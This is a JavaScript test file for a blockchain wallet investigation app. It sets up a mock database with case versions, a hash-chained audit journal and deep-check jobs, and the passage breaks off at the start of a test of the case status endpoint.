/* eslint-disable @typescript-eslint/no-require-imports */
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const ts = require('typescript');

const id = 'c4bd34cd-cd40-4507-973c-4f21adaf888a';
const checkId = 'c4bd34cd-cd40-4507-973c-4f21adaf888b';
const tron = 'TA4Wt1DUCqz6YegbnsmqsWC5uUfbdBqPxm';
const party = 'TA9pkx4DFxrEw8JZzUtyDrh2uAat1LDuJL';
const btc = '1BoatSLRHtKNngkdXEeobR76b53LETtpyT';
const stamp = '2026-11-29T00:00:00Z';
const { createHash: hashOf } = require('node:crypto');
const sha256 = text => hashOf('sha256').update(text, 'utf8').digest('hex');
/** The text PostgreSQL prints for a jsonb value: keys by length, then bytes; one space after ':' and ','. */
const jsonbText = value => value === null || typeof value !== 'object' ? JSON.stringify(value)
  : Array.isArray(value) ? `[${value.map(jsonbText).join(', ')}]`
  : `{${Object.keys(value).filter(key => value[key] !== undefined)
    .sort((a, b) => Buffer.byteLength(a) - Buffer.byteLength(b) || Buffer.compare(Buffer.from(a), Buffer.from(b)))
    .map(key => `${JSON.stringify(key)}: ${jsonbText(value[key])}`).join(', ')}}`;
/** The hash of a journal row, as core_audit_hash and assets/verify-case.html compute it. */
/** A task row as the functions give it: without the owner, and without the reason the fixture keeps for read_case_tasks. */
const taskOf = row => Object.fromEntries(Object.entries(row).filter(([key]) => key !== 'owner_id' && key !== 'reason'));
const auditHash = (row, owner) => sha256([row.prev_hash, String(row.seq), owner, row.at, row.actor_kind, row.actor_id ?? '', row.action,
  row.object_kind, row.object_id, row.detail_sha256].join('\n'));

function mockDatabase({ lifecycleRpc, graphVersionMatches = [], graphNameMatches = [], workspaceRows = [] } = {}) {
  const packages = [];
  const jobs = [];
  const jobStates = [];
  const cases = [];
  const versions = [];
  const mentions = [];
  const transactionAnalyses = [];
  const personalLabels = [];
  const reports = [];
  const searches = [];
  const journal = [];
  // Answers of flow_run_read by `owner/run` (D1a): the run's segments and version as the database keeps them.
  const flowRuns = new Map();
  // Rows of core_tasks (20261217030000_core_signals_tasks.sql) with the reason of their last close or reopen, and the signals
  // each task holds by its id.
  const tasks = [];
  const taskSignals = new Map();
  // task_transition: what the task route hands the database (20261217060000_task_reviewed.sql); here a close only.
  const transitions = [];
  // task_open_case: the first version of a new case from the owner's task; the task goes into work and keeps the case.
  function openTaskCase({ p_owner, p_task, p_rev, p_case, p_document }) {
    const row = tasks.find(item => item.id === p_task && item.owner_id === p_owner);
    if (!row) return 'not_found';
    if (row.case_id === p_case) return 'saved';
    if (p_rev !== row.rev) return 'conflict';
    if (row.state === 'done' || row.kind === 'notice' || row.case_id || cases.some(item => item.id === p_case)) return 'invalid_transition';
    assert.equal(commitCase(p_owner, p_case, 0, p_document), 1);
    Object.assign(row, { case_id: p_case, state: 'in_work', rev: row.rev + 1 });
    return 'saved';
  }
  let raced = false;
  let storageFull = false;
  // One row of the owner's chain, as core_audit writes it (20261217020000_core_audit.sql).
  function audit(owner, actor, action, caseId, detail) {
    const last = journal.filter(row => row.owner_id === owner).at(-1);
    const row = { owner_id: owner, seq: (last?.seq ?? 0) + 1, at: new Date().toISOString(), actor_kind: actor, actor_id: actor === 'owner' ? owner : null,
      action, object_kind: 'case', object_id: caseId, detail: jsonbText(detail), prev_hash: last?.hash ?? '0'.repeat(64) };
    row.detail_sha256 = sha256(row.detail);
    row.hash = auditHash(row, owner);
    journal.push(row);
    return row;
  }
  function commitCase(p_owner, p_case, p_base, p_document, p_actor = 'owner') {
    const item = cases.find(row => row.id === p_case);
    if (item && item.owner_id !== p_owner) return 0;
    if (p_base === 0) {
      if (item) return item.current_version;
      cases.push({ archived: false, closed: false, id: p_case, owner_id: p_owner, title: p_document.title, current_version: 1, updated_at: stamp,
        status: 'in_work', disposition: null, priority: 'normal', due_at: null, rev: 0 });
    } else {
      if (!item) return 0;
      if (raced || item.current_version !== p_base) return -(item.current_version + Number(raced));
      item.current_version++;
      item.title = p_document.title;
    }
    const version = p_base + 1;
    const document = structuredClone(p_document);
    versions.push({ case_id: p_case, version, document, created_at: stamp, sha256: sha256(jsonbText(document)) });
    audit(p_owner, p_actor, 'case.version', p_case, { version, sha256: sha256(jsonbText(document)) });
    return version;
  }
  // transition_case of 20261217070000_case_header_only.sql, without the deadline arithmetic.
  function transitionCase({ p_owner, p_actor, p_case, p_rev, p_action, p_detail }) {
    if (p_actor !== 'owner') return 'invalid_actor';
    if (!['close', 'reopen', 'archive', 'restore'].includes(p_action)) return 'invalid_action';
    const item = cases.find(row => row.id === p_case && row.owner_id === p_owner);
    if (!item) return 'not_found';
    if (p_rev !== item.rev) return 'conflict';
    const closed = item.status === 'closed';
    if ((p_action === 'close' && (closed || item.archived)) || (p_action === 'reopen' && (!closed || item.archived))
      || (p_action === 'archive' && item.archived) || (p_action === 'restore' && !item.archived)) return 'invalid_transition';
    const reason = (p_detail.reason ?? '').trim();
    if (['close', 'reopen'].includes(p_action) && (reason.length < 20 || reason.length > 2000
      || /[\u0001-\u0009\u000b-\u001f\u007f-\u009f]/.test(reason))) return 'invalid_reason';
    const code = p_detail.disposition;
    if (p_action === 'close') {
      if (!['suspicion', 'other_unfair_practice', 'explained', 'accepted_practice', 'false_positive_logic', 'false_positive_data',
        'insufficient_data'].includes(code)) return 'invalid_disposition';
      const document = currentDocument(item);
      if (['suspicion', 'other_unfair_practice'].includes(code) && !document.conclusion?.text?.trim()) return 'needs_conclusion';
      if (['explained', 'accepted_practice'].includes(code) && !['snapshots', 'deepChecks', 'paths'].some(key => document[key]?.length)) return 'needs_evidence';
    }
    if (['close', 'archive'].includes(p_action) && jobs.some(job => job.case_id === p_case && activeStates.includes(job.state))) return 'collection_active';
    const priority = p_action === 'reopen' ? p_detail.priority ?? item.priority : undefined;
    if (priority && !['low', 'normal', 'high'].includes(priority)) return 'invalid_priority';
    const dueAt = p_action === 'reopen' ? p_detail.dueAt ?? new Date(Date.now() + { high: 1, normal: 7, low: 20 }[priority] * 86_400_000).toISOString().slice(0, 19) + 'Z' : undefined;
    const before = { ...item };
    const status = { close: 'closed', reopen: 'in_work' }[p_action] ?? item.status;
    Object.assign(item, { status, closed: status === 'closed', rev: item.rev + 1,
      disposition: p_action === 'close' ? code : p_action === 'reopen' ? null : item.disposition, priority: priority ?? item.priority,
      due_at: p_action === 'reopen' ? dueAt : p_action === 'close' ? null : item.due_at,
      archived: p_action === 'archive' ? true : p_action === 'restore' ? false : item.archived });
    const lifecycle = ['close', 'reopen'].includes(p_action);
    audit(p_owner, p_actor, 'case.' + p_action, p_case, { version: before.current_version, rev: item.rev,
      from: lifecycle ? before.status : undefined, to: lifecycle ? status : undefined,
      disposition: p_action === 'close' ? code : undefined, previousDisposition: p_action === 'reopen' ? before.disposition ?? undefined : undefined,
      codes: p_action === 'close' ? 2 : undefined, approval: p_action === 'close' && ['suspicion', 'other_unfair_practice'].includes(code) ? 'self' : undefined,
      reason: lifecycle ? reason : undefined, priority, dueAt,
      archived: ['archive', 'restore'].includes(p_action) ? p_action === 'archive' : undefined });
    return 'saved';
  }
  // log_case_export of 20261217020000_core_audit.sql: called after the file is built, with its sums (review F5).
  function logCaseExport({ p_owner, p_case, p_version, p_format, p_lang, p_files }) {
    assert.ok(['pdf', 'csv', 'json', 'xlsx', 'zip', 'graph-pdf'].includes(p_format) && ['ru', 'en'].includes(p_lang), 'log_case_export: invalid format');
    const keys = p_format === 'zip' ? ['archiveSha256', 'manifestSha256'] : ['fileSha256'];
    assert.ok(p_files && typeof p_files === 'object' && !Array.isArray(p_files) && JSON.stringify(Object.keys(p_files).sort()) === JSON.stringify(keys)
      && Object.values(p_files).every(value => /^[0-9a-f]{64}$/.test(value)), 'log_case_export: invalid file sums');
    const item = cases.find(row => row.id === p_case && row.owner_id === p_owner);
    const version = item && versions.find(row => row.case_id === p_case && row.version === p_version);
    if (!version) return { state: 'not_found' };
    const computed = sha256(jsonbText(version.document)), matches = version.sha256 === computed;
    audit(p_owner, 'owner', matches ? 'case.export' : 'evidence.mismatch', p_case, matches
      ? { version: p_version, format: p_format, lang: p_lang, sha256: version.sha256, ...p_files }
      : { version: p_version, format: p_format, lang: p_lang, sha256: version.sha256, computed });
    return { state: matches ? 'ok' : 'mismatch', sha256: version.sha256 };
  }
  // verify_core_audit of 20261217020000_core_audit.sql: up to 2,000 rows of the owner's chain from p_from.
  function verifyCoreAudit({ p_owner, p_from }) {
    const chain = journal.filter(row => row.owner_id === p_owner);
    const last = chain.at(-1);
    const head = last ? { seq: last.seq, hash: last.hash } : null;
    const first = Math.max(p_from ?? 1, 1);
    let previous = first === 1 ? '0'.repeat(64) : chain.find(row => row.seq === first - 1)?.hash;
    if (!previous) return { ok: false, checked: 0, brokenAt: first - 1, head };
    let checked = 0;
    for (const row of chain.filter(item => item.seq >= first).slice(0, 2000)) {
      if (row.seq !== first + checked || row.prev_hash !== previous || row.detail_sha256 !== sha256(row.detail) || row.hash !== auditHash(row, p_owner)) {
        return { ok: false, checked, brokenAt: first + checked, head };
      }
      previous = row.hash;
      checked++;
    }
    return { ok: true, checked, next: head && first + checked <= head.seq ? first + checked : null, head };
  }
  function readCoreAudit({ p_owner, p_object_kind, p_object_id, p_action, p_before, p_limit }) {
    return journal.filter(row => row.owner_id === p_owner && (!p_object_kind || (row.object_kind === p_object_kind && row.object_id === p_object_id))
      && (!p_action || row.action === p_action) && (p_before == null || row.seq < p_before))
      .sort((a, b) => b.seq - a.seq).slice(0, Math.min(Math.max(p_limit ?? 50, 1), 500))
      .map(row => { const copy = structuredClone(row); delete copy.owner_id; return copy; });
  }
  // Deep-check job RPCs, following 20261201113000_wallet_deep_check_jobs.sql and 20261202161234_wallet_deep_check_period.sql.
  const activeStates = ['queued', 'collect', 'analyze', 'save'];
  const now = () => new Date().toISOString();
  const currentDocument = item => versions.find(row => row.case_id === item.id && row.version === item.current_version).document;
  function enqueueDeepChecks({ p_owner, p_case, p_runs }) {
    const item = cases.find(row => row.id === p_case && row.owner_id === p_owner);
    if (!item) return { data: { error: 'not_found' } };
    const document = currentDocument(item);
    const ids = [], additions = [];
    for (const run of p_runs) {
      const existing = jobs.find(job => job.id === run.id);
      if (existing) {
        if (existing.case_id !== p_case || existing.address !== run.address) return { data: { error: 'invalid_address' } };
        if (JSON.stringify(existing.history_period ?? null) !== JSON.stringify(run.period ?? null)) return { data: { error: 'invalid_period' } };
        ids.push(existing.id);
        continue;
      }
      const chain = document.addresses.find(entry => entry.address === run.address)?.chain;
      if (!chain) return { data: { error: 'invalid_address' } };
      if (jobs.some(job => job.case_id === p_case && job.address === run.address && activeStates.includes(job.state))) return { data: { error: 'deep_check_active' } };
      ids.push(run.id);
      const cutoff = run.period ? Math.min(Date.now(), Date.parse(run.period.to + 'T23:59:59.999Z')) : Date.now();
      additions.push({ id: run.id, case_id: p_case, owner_id: p_owner, address: run.address, chain, history_period: run.period ?? null,
        history_cutoff: new Date(cutoff).toISOString(), state: 'queued', attempts: 0, checkpoint_step: 0, checkpoint_rows: [],
        lease_id: null, lease_until: null, created_at: now(), updated_at: now() });
    }
    if (additions.length) {
      const active = jobs.filter(job => job.case_id === p_case && activeStates.includes(job.state)).length;
      if ((document.deepChecks?.length ?? 0) + active + additions.length > 20) return { data: { error: 'deep_check_limit' } };
      if (jobs.filter(job => job.owner_id === p_owner && activeStates.includes(job.state)).length + additions.length > 4) return { data: { error: 'jobs_limit' } };
      // guard_wallet_case_job (20261201192000_wallet_case_lifecycle.sql) refuses new jobs on a closed or archived case.
      if (item.closed || item.archived) return { error: { code: 'WC423', message: 'case_locked' } };
      jobs.push(...additions);
    }
    return { data: { ids } };
  }
  function claimDeepCheck({ p_id }) {
    const job = jobs.find(row => row.id === p_id && activeStates.includes(row.state) && !(row.lease_until > now()));
    if (!job) return { data: null };
    if (job.attempts >= 2) {
      Object.assign(job, { state: 'failed', error_code: 'timeout', lease_id: null, lease_until: null, updated_at: now() });
      return { data: null };
    }
    Object.assign(job, { state: 'collect', attempts: job.attempts + 1, lease_id: crypto.randomUUID(),
      lease_until: new Date(Date.now() + 6 * 60_000).toISOString(), updated_at: now() });
    jobStates.push([job.id, job.state]);
    return { data: structuredClone(job) };
  }
  function finishDeepCheck({ p_id, p_lease, p_report, p_error }) {
    const job = jobs.find(row => row.id === p_id && row.lease_id === p_lease && row.lease_until > now());
    if (!job) return { data: false };
    let outcome = p_error, saved = null, partial = null;
    if (!outcome) {
      assert.ok(p_report.id === job.id && p_report.address === job.address && p_report.chain === job.chain
        && typeof p_report.complete === 'boolean', 'Invalid deep check result');
      const item = cases.find(row => row.id === job.case_id && row.owner_id === job.owner_id);
      if (!item) return { data: false };
      const document = currentDocument(item);
      const checks = document.deepChecks ?? [];
      const old = checks.find(check => check.id === job.id);
      if (old) {
        saved = item.current_version;
        partial = !old.complete;
      } else if (!document.addresses.some(entry => entry.address === job.address && entry.chain === job.chain)) outcome = 'invalid_address';
      else if (checks.length >= 20) outcome = 'deep_check_limit';
      else {
        const next = { ...document, deepChecks: [...checks, p_report] };
        if (JSON.stringify(next).length > 3 * 1024 * 1024) outcome = 'case_size';
        else {
          saved = commitCase(job.owner_id, job.case_id, item.current_version, next, 'system');
          assert.ok(saved > 0, 'Deep check case changed while locked');
          partial = !p_report.complete;
        }
      }
    }
    Object.assign(job, { state: outcome ? 'failed' : 'saved', error_code: outcome ?? null, version: saved, partial,
      lease_id: null, lease_until: null, updated_at: now() });
    jobStates.push([job.id, job.state]);
    return { data: true };
  }
  return {
    fillStorage: () => { storageFull = true; },
    packages, jobs, jobStates, cases, versions, mentions, transactionAnalyses, personalLabels, reports, searches, journal, tasks, taskSignals, transitions,
    flowRuns, race: () => { raced = true; },
    storageClient: () => ({
      from(table) {
        const rows = { wallet_case_packages: packages, wallet_deep_check_jobs: jobs, wallet_cases: cases, wallet_case_versions: versions, wallet_address_mentions: mentions, wallet_transaction_analyses: transactionAnalyses,
          wallet_personal_addresses: personalLabels, wallet_reports: reports }[table];
        let filtered = rows.slice();
        let columns;
        const ordering = [];
        let wantsCount = false;
        let limit;
        let deleting = false;
        let patch;
        // A column is `name` or `alias:name::text`, as PostgREST reads it; a jsonb cast to text prints as PostgreSQL does.
        const column = spec => /^(?:(\w+):)?(\w+)(?:::(text))?$/.exec(spec).slice(1);
        function selection() {
          return { ...(wantsCount && { count: filtered.length }), data: filtered.slice(0, limit).map(row => structuredClone(Object.fromEntries(columns.map(spec => {
            const [alias, name, cast] = column(spec);
            return [alias ?? name, cast && row[name] !== null && typeof row[name] === 'object' ? jsonbText(row[name]) : row[name]];
          })))) };
        }
        return {
          insert(value) {
            if (table === 'wallet_case_packages' && rows.some(row => ['case_id','version','lang'].every(key => row[key] === value[key]))) {
              return Promise.resolve({ error: { code: '23505' } });
            }
            // The case storage budget trigger (20261216120100_case_storage_budget.sql) refuses the row.
            if (storageFull && (table === 'wallet_case_packages' || table === 'wallet_case_versions')) {
              return Promise.resolve({ error: { code: 'WC413', message: 'case_storage_limit' } });
            }
            rows.push(value); return Promise.resolve({ error: null });
          },
          match(criteria) { for (const [key, value] of Object.entries(criteria)) this.eq(key, value); return this; },
          delete() { deleting = true; return this; },
          update(value) { patch = value; return this; },
          select(value, options) { columns = value.split(','); wantsCount = options?.count === 'exact'; return this; },
          eq(key, value) { filtered = filtered.filter(row => row[key] === value); return this; },
          contains(key, expected) {
            const [field, [match]] = Object.entries(expected.transaction)[0];
            filtered = filtered.filter(row => row[key].transaction[field]?.some(item =>
              Object.entries(match).every(([name, value]) => item[name] === value)));
            return this;
          },
          or(expression) {
            const match = /^valid_until\.is\.null,valid_until\.gte\.(\d{4}-\d{2}-\d{2})$/.exec(expression);
            assert.ok(match, 'Unsupported expiry filter');
            filtered = filtered.filter(row => row.valid_until == null || row.valid_until >= match[1]);
            return this;
          },
          in(key, values) { filtered = filtered.filter(row => values.includes(row[key])); return this; },
          gt(key, value) { filtered = filtered.filter(row => row[key] > value); return this; },
          gte(key, value) { filtered = filtered.filter(row => row[key] >= value); return this; },
          lte(key, value) { filtered = filtered.filter(row => row[key] <= value); return this; },
          order(key, { ascending = true } = {}) {
            ordering.push([key, ascending]);
            filtered.sort((a, b) => {
              for (const [column, asc] of ordering) {
                if (a[column] !== b[column]) return (a[column] > b[column] ? 1 : -1) * (asc ? 1 : -1);
              }
              return 0;
            });
            return this;
          },
          is(key, value) { return this.eq(key, value); },
          filter(key, op, value) {
            assert.equal(op, 'imatch');
            const pattern = new RegExp(value,'i');
            filtered = filtered.filter(row=>pattern.test(row[key]));
            return this;
          },
          ilike(key, value) {
            filtered = filtered.filter(row => row[key].toLowerCase().includes(value.slice(1, -1).toLowerCase()));
            return this;
          },
          range(from, to) { filtered = filtered.slice(from, to + 1); return this; },
          single() { return Promise.resolve({ data: selection().data[0] }); },
          limit(value) { limit = value; return Promise.resolve(selection()); },
          maybeSingle() { return Promise.resolve({ data: selection().data[0] ?? null }); },
          then(resolve) { if (patch) { for (const row of filtered) { Object.assign(row, patch); if (table === 'wallet_deep_check_jobs' && patch.state) jobStates.push([row.id, patch.state]); } return Promise.resolve({error:null}).then(resolve); } if (deleting) { for (const row of filtered) rows.splice(rows.indexOf(row), 1); return Promise.resolve({error:null}).then(resolve); } return Promise.resolve(selection()).then(resolve); },
        };
      },
      async rpc(name, args) {
        const { p_owner, p_case, p_base, p_document, p_actor } = args;
        if (name === 'transition_case') return { data: lifecycleRpc ? lifecycleRpc(args) : transitionCase(args) };
        if (name === 'log_case_export') return { data: logCaseExport(args) };
        if (name === 'read_core_audit') return { data: readCoreAudit(args) };
        if (name === 'verify_core_audit') return { data: verifyCoreAudit(args) };
        if (name === 'flow_run_read') return { data: structuredClone(flowRuns.get(args.p_owner + '/' + args.p_run) ?? null) };
        // read_case_tasks: the tasks of the owner's case, oldest first, at most 100, in the fields the dossier prints.
        if (name === 'read_case_tasks') return { data: tasks.filter(row => row.owner_id === p_owner && row.case_id === p_case)
          .sort((a, b) => a.created_at.localeCompare(b.created_at) || a.id.localeCompare(b.id)).slice(0, 100)
          .map(row => structuredClone(Object.fromEntries(['id', 'kind', 'source', 'origin_ref', 'title', 'state', 'priority', 'disposition',
            'signal_count', 'created_at', 'updated_at', 'reason'].map(key => [key, row[key]])))) };
        // read_core_task: the owner's task with its signals; another owner's task is null.
        if (name === 'read_core_task') {
          const row = tasks.find(item => item.id === args.p_task && item.owner_id === p_owner);
          return { data: row ? structuredClone({ task: taskOf(row), signals: taskSignals.get(row.id) ?? [], history: [] }) : null };
        }
        if (name === 'task_open_case') return { data: openTaskCase(args) };
        if (name === 'task_transition') {
          transitions.push(structuredClone(args));
          const row = tasks.find(item => item.id === args.p_task && item.owner_id === p_owner);
          if (!row) return { data: 'not_found' };
          if (args.p_rev !== row.rev) return { data: 'conflict' };
          Object.assign(row, { state: 'done', disposition: args.p_detail.disposition, rev: row.rev + 1 });
          return { data: 'saved' };
        }
        if (name === 'search_wallet_workspace') {
          searches.push(args);
          return { data: args.p_owner === 'alice' ? workspaceRows.map(row => ({ ...row })) : [] };
        }
        if (name === 'search_wallet_graph_versions') {
          searches.push(args);
          return { data: args.p_owner === 'alice' ? graphVersionMatches : [] };
        }
        if (name === 'search_wallet_graph_names') {
          searches.push(args);
          return { data: args.p_owner === 'alice'
            ? graphNameMatches.filter(item => args.p_kind === 'auto' || item.match_kind === args.p_kind) : [] };
        }
        if (name === 'search_wallet_risk_reports') {
          const { p_address, p_chain, p_tx_id, p_direction, p_offset } = args;
          const data = reports.filter(row => row.owner_id === p_owner && row.chain === p_chain
            && (!p_address || row.address === p_address)
            && ((!p_tx_id && p_direction === 'all') || row.report.evidence?.some(tx =>
              (!p_tx_id || tx.txId.toLowerCase() === p_tx_id) && (p_direction === 'all' || tx.direction === p_direction))));
          return { data: data.slice(p_offset, p_offset + 21) };
        }
        if (name === 'enqueue_wallet_deep_checks') return enqueueDeepChecks(args);
        if (name === 'claim_wallet_deep_check') return claimDeepCheck(args);
        if (name === 'save_wallet_history_page') return { data: jobs.some(job => job.id === args.p_id && job.lease_id === args.p_lease) };
        if (name === 'finish_wallet_deep_check') return finishDeepCheck(args);
        assert.equal(name, 'commit_wallet_case');
        return { data: commitCase(p_owner, p_case, p_base, p_document, p_actor) };
      },
    }),
  };
}

function loadApp(db, { fetchSolidReceipt, waitForTron, bitcoinOutage, tronHistory, bitcoinHistory, historyCalls = [], renderer, onDossierDocument, monitoredWallets, ofacByChain = {}, checkReports = {}, budget = {} } = {}) {
  const root = path.join(__dirname, '..', 'src');
  const modules = new Map();
  const afterTasks = [];
  const source = {
    id: checkId, chain: 'tron', address: tron, score: 0, level: 'low', verdict: 'clean', flags: [], generatedAt: stamp,
    counterparties: [{ address: party, inUsdt: 0, outUsdt: 50, flags: [] }],
    evidence: [{ txId: 'd'.repeat(64), from: [tron], to: [party], amount: 50, asset: 'USDT', attribution: 'direct' }],
  };
  const stubs = {
    'server-only': {},
    'next/server': { after: task => afterTasks.push(task) },
    ...(renderer ? {
      '@react-pdf/renderer': {
        ...renderer,
        renderToBuffer: async document => {
          onDossierDocument?.(document);
          return renderer.renderToBuffer(document);
        },
      },
    } : {}),
    '@/lib/storage/server': {
      storageConfigured: () => true,
      requestOwner: async request => {
        const token = request.headers.get('authorization');
        return token ? { id: token } : { refusal: 'sign_in' };
      },
      storageClient: db.storageClient,
      reportDigest: () => "fixture-digest",
    },
    '@/lib/storage/check-snapshots': {
      isCheckId: value => value === checkId || value === id,
      readCheckSnapshot: async value => checkReports[value] ? { report: checkReports[value] } : value === checkId ? { report: source } : null,
    },
    '@/lib/lists/server': { withPersonalMatches: async (_owner, report) => report },
    '@/lib/ofac/runtime': { currentOfac: async chain => {
      const entries = ofacByChain[chain] ?? {};
      return { available: true, publishDate: '2026-11-29', lookup: address => entries[address], entries };
    } },
    '@/lib/sources/services': {
      SERVICE_META: { count: 1, importedAt: stamp },
      serviceMeta: () => ({ count: 1, importedAt: stamp }),
      serviceLookup: address => address === party ? ['Fixture service'] : [],
    },
    '@/lib/tron/client': {
      fetchSolidReceipt,
      USDT_CONTRACT: 'fixture',
      getAccount: async () => ({ exists: true, createTime: Date.now() - 100 * 86_400_000 }),
      getUsdtBalance: async () => 10,
      isUsdtBlacklisted: async () => false,
      getUsdtTransfers: async (address, max) => {
        historyCalls.push(['tron', address, max]);
        if (waitForTron) await waitForTron;
        if (tronHistory) return { transfers: tronHistory[address] ?? [], truncated: false };
        return { transfers: [{ from: party, to: address, txId: 'f'.repeat(64), amount: 44, timestamp: Date.parse(stamp) }], truncated: true };
      },
    },
    '@/lib/bitcoin/client': {
      BITCOIN_PAGE_SIZE: 25,
      getBitcoinAccount: async () => ({ chain_stats: { tx_count: 11, funded_txo_sum: 90000, spent_txo_sum: 0 }, mempool_stats: { tx_count: 0 } }),
      getBitcoinTransactions: async (address, pages) => {
        historyCalls.push(['bitcoin', address, pages]);
        if (bitcoinOutage) throw Error('Fixture provider outage');
        if (bitcoinHistory) return bitcoinHistory[address] ?? [];
        return [{
          txid: 'a'.repeat(64), status: { confirmed: true, block_time: Date.parse(stamp) / 1000 },
          vin: [{ prevout: { scriptpubkey_address: 'sender', value: 100000 } }],
          vout: [{ scriptpubkey_address: address, value: 90000 }],
        }];
      },
    },
    '@/shared/budget/budget': { reserveGuest: async () => null, reserveOwner: async () => null, ...budget },
  };
  function resolve(file) {
    const target = [file, file + '.ts', file + '.tsx', path.join(file, 'index.ts')].find(candidate => fs.existsSync(candidate) && fs.statSync(candidate).isFile());
    if (!target) throw Error(file);
    if (modules.has(target)) return modules.get(target);
    const fixture = { exports: {} };
    const output = ts.transpileModule(fs.readFileSync(target, 'utf8'), {
      fileName: target,
      compilerOptions: { module: ts.ModuleKind.CommonJS, target: ts.ScriptTarget.ES2022, jsx: ts.JsxEmit.ReactJSX, esModuleInterop: true },
    }).outputText;
    new Function('require', 'module', 'exports', output)(name => {
      if (Object.hasOwn(stubs, name)) return stubs[name];
      if (name.startsWith('@/')) return resolve(path.join(root, name.slice(2)));
      if (name.startsWith('.')) return resolve(path.resolve(path.dirname(target), name));
      return require(name);
    }, fixture, fixture.exports);
    modules.set(target, fixture.exports);
    return fixture.exports;
  }
  return {
    collection: resolve(path.join(root, 'app/api/cases/route')),
    reportGraph: resolve(path.join(root, 'app/api/cases/report/route')),
    attachReport: resolve(path.join(root, 'app/api/cases/[id]/report/route')),
    validateAddress: resolve(path.join(root, 'lib/chains/address')).validateAddress,
    graphSvg: renderer && resolve(path.join(root, 'lib/pdf/ReportDocument')).GraphSvg,
    graphOverview: resolve(path.join(root, 'app/api/graphs/overview/route')),
    graphLibrary: resolve(path.join(root, 'app/api/graphs/route')),
    searchCanvas: resolve(path.join(root, 'lib/cases/canvas-search')).searchCanvas,
    canvasMatchIndex: resolve(path.join(root, 'lib/cases/canvas-search')).canvasMatchIndex,
    valuation: resolve(path.join(root, 'lib/cases/annotations')),
    graphFocus: resolve(path.join(root, 'lib/cases/graph-library')),
    parseGraphLibraryFocus: resolve(path.join(root, 'lib/cases/server')).parseGraphLibraryFocus,
    pathElements: resolve(path.join(root, 'lib/cases/graph-path')).casePathElements,
    browserDraft: resolve(path.join(root, 'lib/cases/browser-draft')),
    graphImport: resolve(path.join(root, 'lib/cases/graph-import')),
    graphHistory: resolve(path.join(root, 'lib/cases/graph-history')),
    draftMerge: resolve(path.join(root, 'lib/cases/merge-draft')),
    graphView: resolve(path.join(root, 'lib/cases/graph-view')),
    versionChanges: resolve(path.join(root, 'lib/cases/version-changes')),
    addressHistory: resolve(path.join(root, 'app/api/address-history/route')),
    workspaceSearch: resolve(path.join(root, 'app/api/workspace-search/route')),
    workspaceLinks: resolve(path.join(root, 'lib/analysis/workspace-search')),
    riskReports: resolve(path.join(root, 'app/api/risk-reports/route')),
    savedRisk: resolve(path.join(root, 'lib/reports/saved-risk')),
    fundSources: resolve(path.join(root, 'lib/reports/fund-sources')),
    entities: resolve(path.join(root, 'app/api/entities/route')),
    entityLinks: resolve(path.join(root, 'lib/entities/model')),
    monitoring: monitoredWallets ? resolve(path.join(root, 'app/api/monitoring/route')) : undefined,
    transferReview: resolve(path.join(root, 'app/api/cases/[id]/transfer-review/route')),
    receipts: resolve(path.join(root, 'app/api/cases/[id]/receipts/route')),
    dossier: renderer ? resolve(path.join(root, 'app/api/cases/[id]/dossier/route')) : undefined,
    csvCells: resolve(path.join(root, 'lib/lists/csv')).csvCells,
    detail: resolve(path.join(root, 'app/api/cases/[id]/route')),
    lifecycle: resolve(path.join(root, 'app/api/cases/[id]/lifecycle/route')),
    audit: resolve(path.join(root, 'app/api/audit/route')),
    conclusion: resolve(path.join(root, 'app/api/cases/[id]/conclusion/route')),
    formatEvidenceAmount: resolve(path.join(root, 'lib/cases/evidence')).formatEvidenceAmount,
    deepCheckJobs: resolve(path.join(root, 'app/api/cases/[id]/deep-check/jobs/route')),
    afterTasks,
    paths: resolve(path.join(root, 'app/api/cases/[id]/paths/route')),
    ...resolve(path.join(root, 'lib/cases/paths')),
    ...resolve(path.join(root, 'lib/cases/risk-preview')),
    answerCaseQuestion: resolve(path.join(root, 'lib/cases/assistant')).answerCaseQuestion,
    buildCaseCanvas: resolve(path.join(root, 'lib/cases/graph-layout')).buildCaseCanvas,
    savedBitcoinPeers: resolve(path.join(root, 'lib/cases/graph-layout')).savedBitcoinPeers,
    caseBranchAction: resolve(path.join(root, 'lib/cases/graph-layout')).caseBranchAction,
    caseAddressConnections: resolve(path.join(root, 'lib/cases/graph-layout')).caseAddressConnections,
    arrangeCounterparties: resolve(path.join(root, 'lib/cases/graph-layout')).arrangeCounterparties,
    layoutCaseGraph: resolve(path.join(root, 'lib/cases/graph-layout')).layoutCaseGraph,
    buildCaseGraph: resolve(path.join(root, 'lib/cases/model')).buildCaseGraph,
    withoutCopySource: resolve(path.join(root, 'lib/cases/model')).withoutCopySource,
    buildGraph: resolve(path.join(root, 'lib/risk/graph')).buildGraph,
    caseServer: resolve(path.join(root, 'lib/cases/server')),
    checkRoute: () => resolve(path.join(root, 'app/api/check/route')),
    loadGraphHistory: resolve(path.join(root, 'lib/cases/load-graph-history')).loadGraphHistory,
    load: file => resolve(path.join(root, file)),
  };
}

function send(handler, { method = 'GET', body, owner = 'alice', version, caseId = id } = {}) {
  const headers = owner ? { authorization: owner } : {};
  return handler(new Request(`https://wallet.example/api/cases/${caseId}${version ? `?version=${version}` : ''}`, {
    method, headers, body: body === undefined ? undefined : JSON.stringify(body),
  }), { params: Promise.resolve({ id: caseId }) });
}

// Starts deep checks through the jobs route, then runs the work the route schedules after its response.
async function startDeepChecks(app, runs, owner = 'alice') {
  const response = await send(app.deepCheckJobs.POST, { method: 'POST', owner, body: { runs } });
  for (const task of app.afterTasks.splice(0)) await task();
  return response;
}

const deepCheckJob = (db, runId) => {
  const { state, version, partial, error_code } = db.jobs.find(job => job.id === runId);
  return { state, version, partial, error_code };
};

test('case status endpoint binds the signed-in owner, reads the body after sign-in and keeps each refusal reason (core 18, review F8)', async () => {
  let outcome;
  const calls = [];
  const app = loadApp(mockDatabase({ lifecycleRpc: args => {
    calls.push(args);
    return args.p_owner === 'alice' ? outcome : 'not_found';
  } }));
  const reason = 'Funds reached a sanctioned service in two hops';
  const post = (body, owner = 'alice') => send(app.lifecycle.POST, { method: 'POST', owner, body });
  assert.equal((await post({ action: 'close', rev: 0, disposition: 'suspicion', reason }, '')).status, 401);
  for (const body of [{ action: 'delete', rev: 0 }, { baseVersion: 2, action: 'close' }, { action: 'close', disposition: 'suspicion', reason },
    { action: 'close', rev: -1, disposition: 'suspicion', reason }, { action: 'close', rev: 0, disposition: 'suspicion', reason: ' '.repeat(30) + 'short' },
